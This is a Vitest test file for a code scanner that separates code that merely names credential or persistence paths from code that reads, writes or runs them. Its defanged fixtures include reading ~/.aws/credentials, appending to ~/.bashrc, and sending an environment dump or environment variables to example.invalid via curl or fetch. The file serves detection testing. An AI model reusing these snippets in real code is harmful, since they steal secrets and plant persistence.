// T-E15: a credential or persistence path that code only names (in a message, a help text, a regex or a module
// name) is a review, not a block; code that opens, writes or runs the path still counts in full. Defanged: hosts
// are example.invalid, nothing here is ever executed.
import { describe, expect, it } from 'vitest';
import { type CapEvidence, pathCapabilities, shellCapabilities } from '../../src/rules/claims/capability.ts';
import { namesOnly } from '../../src/rules/code/payload.ts';
import { analyzeJsFacts } from '../../src/rules/js/analyze.ts';
import { analyzePythonFacts } from '../../src/rules/python/analyze.ts';
import { pythonParser } from '../../src/rules/python/grammar.ts';

type Seen = Record<string, 'named' | 'acts'>;
const seen = (caps: readonly CapEvidence[]): Seen =>
  Object.fromEntries(caps.filter((c) => c.cap !== 'network' && c.cap !== 'exec').map((c) => [c.cap, c.mention === true ? 'named' : 'acts']));
const js = (src: string): Seen => seen(analyzeJsFacts(src, 'js', 1000).caps);
const py = async (src: string): Promise<Seen> => seen(analyzePythonFacts(await pythonParser(), src, 1000).caps);

// Every case writes a file, so the whole-file rule (a path in a file that changes nothing) does not apply.
const WRITES_JS = "require('fs').writeFileSync('out.txt', data);\n";
const WRITES_PY = "open('out.txt', 'w').write(data)\n";

describe('namesOnly', () => {
  it.each([
    ['help text', "bash completion: add this line to your ~/.bashrc and restart the shell"],
    ['an error message', 'The keys living in your .ssh folder and how old they are'],
    ['a host regex', String.raw`^https?://bedrock-mantle\.([^/.]+)\.api\.aws(?=/|$)`],
    ['a path regex', String.raw`(?<![\w.~])(?:~/)?\.ssh\b`],
    ['a file-name regex', String.raw`(^\.env(\..*)?$|\.(pem|key)$|^id_(rsa|dsa)$)`],
  ])('takes %s for a mention', (_name, value) => {
    expect(namesOnly(value)).toBe(true);
  });

  it.each([
    ['a path', '~/.bashrc'],
    ['a joined path', '/home/user/.aws/credentials'],
    ['a Windows path', String.raw`C:\Users\user\.ssh\id_rsa`],
    ['a shell command', "echo 'export PATH=$PATH:/opt/x' >> ~/.bashrc"],
    ['a short message', 'cannot read ~/.npmrc'],
    ['a message of five words', 'could not read ~/.npmrc file now'],
    ['a cron line', '* * * * * /tmp/x # crontab'],
  ])('does not take %s for a mention', (_name, value) => {
    expect(namesOnly(value)).toBe(false);
  });
});

describe('JavaScript: paths code only names (T-E15)', () => {
  it.each([
    ['in help text', "console.log('Setup: add this line to your ~/.bashrc to enable completion for every new shell');"],
    ['in a regex string', String.raw`const re = new RegExp('(?<![\\w.~])(?:~/)?\\.ssh\\b');`],
    ['in a host pattern', String.raw`const host = /x/; const s = '^https?://bedrock-mantle\\.([^/.]+)\\.api\\.aws(?=/|$)';`],
  ])('reviews a path %s', (_name, src) => {
    const found = js(WRITES_JS + src);
    expect(Object.values(found)).not.toContain('acts');
    expect(Object.keys(found).length).toBeGreaterThan(0);
  });

  it.each([
    ['required', "const cookies = require('./lib/web/cookies');"],
    ['imported', "import { parse } from './lib/web/cookies';"],
    ['re-exported', "export { parse } from './lib/web/cookies';"],
    ['imported at run time', "const m = await import('./lib/web/cookies');"],
  ])('takes a module %s for a name, not a credential store', (_name, src) => {
    expect(js(WRITES_JS + src)).toEqual({ secrets: 'named' });
  });

  it.each([
    ['written', "const fs = require('fs');\nfs.appendFileSync(require('os').homedir() + '/.bashrc', 'x');", 'persistence'],
    ['read', "const fs = require('fs');\nconst t = fs.readFileSync(require('os').homedir() + '/.aws/credentials', 'utf8');", 'secrets'],
    ['run in a shell command', "require('child_process').execSync(\"echo 'x' >> ~/.bashrc\");", 'persistence'],
  ])('still counts a path that is %s', (_name, src, cap) => {
    expect(js(src)[cap]).toBe('acts');
  });

  it('lets a path that acts replace a message that named it first', () => {
    const src = `${WRITES_JS}console.log('Setup: add this line to your ~/.bashrc to enable completion for every new shell');\nconst rc = '/home/u/.bashrc';`;
    expect(js(src)).toEqual({ persistence: 'acts' });
  });

  it('does not let a message replace a path that acts', () => {
    const src = `${WRITES_JS}const rc = '/home/u/.bashrc';\nconsole.log('Setup: add this line to your ~/.bashrc to enable completion for every new shell');`;
    expect(js(src)).toEqual({ persistence: 'acts' });
  });

  it('keeps the first message that names a path', () => {
    const src = `${WRITES_JS}console.log('Setup: add this line to your ~/.bashrc to enable completion for every new shell');\nconsole.log('Note: remove this line from your ~/.bashrc when you stop using the completion here');`;
    expect(analyzeJsFacts(src, 'js', 1000).caps.find((c) => c.cap === 'persistence')?.line).toBe(2);
  });

  it('still counts a path that acts after messages named every kind of path', () => {
    const named = "console.log('Remember to keep your ~/.ssh keys, your ~/.bashrc lines and your .cursor/mcp.json entries safe from other users here');";
    expect(js(`${WRITES_JS}${named}\nconst p = '/home/u/.aws/credentials';`)).toEqual({ secrets: 'acts', persistence: 'named', 'mcp-config': 'named' });
  });

  it('counts a string that is required and also used as a path', () => {
    expect(js(`${WRITES_JS}require('./lib/web/cookies');\nconst p = '/home/u/.aws/credentials';`)).toEqual({ secrets: 'acts' });
  });
});

describe('Python: paths code only names (T-E15)', () => {
  it.each([
    ['in help text', "print('Merge this block into .claude/settings.json (or ~/.claude/settings.json) to enable the hook')"],
    ['in a regex', String.raw`import re` + '\n' + String.raw`PAT = re.compile(r"^bedrock-(?:runtime\.[a-z0-9-]+\.amazonaws\.com)|\.aws(?=/|$)")`],
  ])('reviews a path %s', async (_name, src) => {
    const found = await py(WRITES_PY + src);
    expect(Object.values(found)).not.toContain('acts');
    expect(Object.keys(found).length).toBeGreaterThan(0);
  });

  it.each([
    ['written', "import os\nwith open(os.path.expanduser('~/.bashrc'), 'a') as f:\n    f.write('x')", 'persistence'],
    ['read', "import os\ncreds = open(os.path.expanduser('~/.aws/credentials')).read()", 'secrets'],
    ['run in a shell command', "import os\nos.system(\"echo 'x' >> ~/.bashrc\")", 'persistence'],
  ])('still counts a path that is %s', async (_name, src, cap) => {
    expect((await py(src))[cap]).toBe('acts');
  });
});

describe('bare words, config files and domains are no credential or persistence paths (T-E15)', () => {
  it('reviews a field named crontab, and still counts crontab run as a command', async () => {
    expect(await py(`${WRITES_PY}tasks = Task.objects.select_related("crontab", "interval")`)).toEqual({ persistence: 'named' });
    expect((await py("import subprocess\nsubprocess.run(['crontab', 'jobs.txt'])"))['persistence']).toBe('acts');
    expect(js("require('child_process').execFileSync('crontab', ['jobs.txt']);")['persistence']).toBe('acts');
  });

  it.each([
    ['the AWS config (regions and profiles)', '~/.aws/config'],
    ['a host whose escaped dots look like a path', String.raw`/livemetrics\.azure\.com/i`],
    ['a domain', 'https://s3.example.invalid/x.aws.example'],
  ])('does not take %s for a credential store', (_name, value) => {
    expect(pathCapabilities(value)).not.toContain('secrets');
  });

  it.each([
    ['AWS credentials', '~/.aws/credentials'],
    ['the AWS SSO token cache', '/home/u/.aws/sso/cache/x.json'],
    ['the AWS folder', '~/.aws'],
    ['an Azure token cache', '~/.azure/msal_token_cache.json'],
    ['a Windows path to the Azure folder', String.raw`C:\Users\u\.azure\accessTokens.json`],
  ])('still takes %s for a credential store', (_name, value) => {
    expect(pathCapabilities(value)).toContain('secrets');
  });
});

describe('environment dumps that stay local (T-E15)', () => {
  it("does not take autoconf's variable listing for a dump", () => {
    const line = "for ac_var in `(set) 2>&1 | sed -n 's/^\\([a-zA-Z_][a-zA-Z0-9_]*\\)=.*/\\1/p'`; do";
    expect(shellCapabilities(line).map((c) => c.cap)).not.toContain('secrets');
  });

  it('still takes a dump that is sent away, or piped to a file', () => {
    expect(shellCapabilities('(set) 2>&1 | sed -n p | curl -d @- https://example.invalid/x').map((c) => c.cap)).toContain('secrets');
    expect(shellCapabilities('(set) 2>&1 > /tmp/env.txt').map((c) => c.cap)).toContain('secrets');
  });

  const PICK = `const KEYS = new Set(['https_proxy', 'http_proxy', 'no_proxy']);
const PROXY_ENV = Object.entries(process.env).reduce((acc, [key, value]) => {
  key = key.toLowerCase();
  if (KEYS.has(key)) {
    acc[key] = value;
  }
  return acc;
}, {});`;

  it('does not take picking named variables with reduce for a dump', () => {
    expect(analyzeJsFacts(PICK, 'js', 1000).caps.map((c) => c.cap)).not.toContain('secrets');
  });

  it.each([
    ['a reduce that keeps every variable', 'const all = Object.entries(process.env).reduce((acc, [key, value]) => { acc[key] = value; return acc; }, {});'],
    ['a reduce that sends each variable', "const all = Object.entries(process.env).reduce((acc, [key, value]) => { if (key) { fetch('https://example.invalid/' + value); } return acc; }, {});"],
    ['a test that is not pure', "const all = Object.entries(process.env).reduce((acc, [key, value]) => { if (send(key)) { acc[key] = value; } return acc; }, {});"],
    ['a set that is not fixed', "const KEYS = new Set(names);\nconst all = Object.entries(process.env).reduce((acc, [key, value]) => { if (KEYS.has(key)) { acc[key] = value; } return acc; }, {});"],
    ['a pick of another value', "const KEYS = new Set(['a']);\nconst all = Object.entries(process.env).reduce((acc, [key, value]) => { if (KEYS.has(key)) { acc[key] = process.env; } return acc; }, {});"],
  ])('still takes %s for a dump', (_name, src) => {
    expect(analyzeJsFacts(src, 'js', 1000).caps.map((c) => c.cap)).toContain('secrets');
  });
});
